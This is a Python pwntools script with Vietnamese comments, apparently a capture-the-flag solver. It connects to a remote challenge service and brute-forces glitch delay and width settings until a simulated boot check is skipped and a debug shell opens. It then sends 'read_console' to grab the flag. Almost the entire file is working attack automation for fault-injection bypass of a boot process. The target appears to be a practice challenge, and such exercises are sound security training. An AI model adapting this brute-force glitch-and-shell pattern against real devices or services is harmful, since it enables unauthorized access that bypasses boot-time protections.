from pwn import *
import time

# CẤU HÌNH
host = 'espilon.net'
port = 34017  # Hãy đảm bảo port này là mới nhất

def solve():
    # Mở rộng dải quét một chút để bù đắp Jitter (nhiễu thời gian)
    # Thử Width từ 5 đến 20 (vì bài này có cơ chế Recovery nên cần xung mạnh)
    widths = range(5, 21)
    delays = range(3402, 3395, -1)

    print(f"[*] Starting optimized attack on {host}:{port}...")

    for w in widths:
        for d in delays:
            r = None
            try:
                # Mở kết nối
                r = remote(host, port, level='error')
                
                # Bước 1: Gửi toàn bộ cấu hình một lượt để giảm Round-Trip Time
                # Điều này giúp script chạy nhanh gấp 3 lần
                cmd = f"set_delay {d}\nset_width {w}\narm\n".encode()
                r.send(cmd)
                
                # Đợi cho đến khi hệ thống sẵn sàng trigger
                r.recvuntil(b"Use 'trigger' to fire.", timeout=1)
                r.recvuntil(b">", timeout=1)
                
                # Bước 2: Kích hoạt Trigger
                r.sendline(b"trigger")
                
                # Bước 3: Đợi kết quả Boot (5000 cycles + độ trễ mạng)
                # Dùng recvuntil để bắt đúng thời điểm hệ thống dừng lại
                boot_log = r.recvuntil(b">", timeout=2).decode(errors='ignore')
                
                print(f"[*] Thử D:{d} W:{w} -> {'[RECOVERED]' if 'recovered' in boot_log.lower() else '[FAILED]'}", end='\r')

                # Bước 4: Kiểm tra dấu hiệu thành công
                # Thành công khi thấy "SKIPPED", "Debug shell" hoặc "glitch detected" mà không có "recovered"
                success_keywords = ["skipped", "debug shell activated", "bypass"]
                if any(k in boot_log.lower() for k in success_keywords):
                    print(f"\n\n" + "!"*50)
                    print(f"[!!!] GLITCH THÀNH CÔNG TẠI D:{d} W:{w}")
                    print(f"[*] Trạng thái: {boot_log.strip()}")
                    
                    # QUAN TRỌNG: Gửi lệnh lấy Flag trên CÙNG kết nối này
                    print("[*] Đang yêu cầu Flag từ Debug Console...")
                    r.sendline(b"read_console")
                    
                    # Đọc sạch buffer để lấy Flag
                    flag_data = r.recvall(timeout=2).decode()
                    print("\n" + "="*50)
                    print(flag_data)
                    print("="*50)
                    return

                r.close()
            except Exception as e:
                if r: r.close()
                continue

    print("\n[-] Đã quét hết dải nhưng chưa thành công. Hãy kiểm tra lại Port hoặc dải Delay.")

if __name__ == "__main__":
    solve()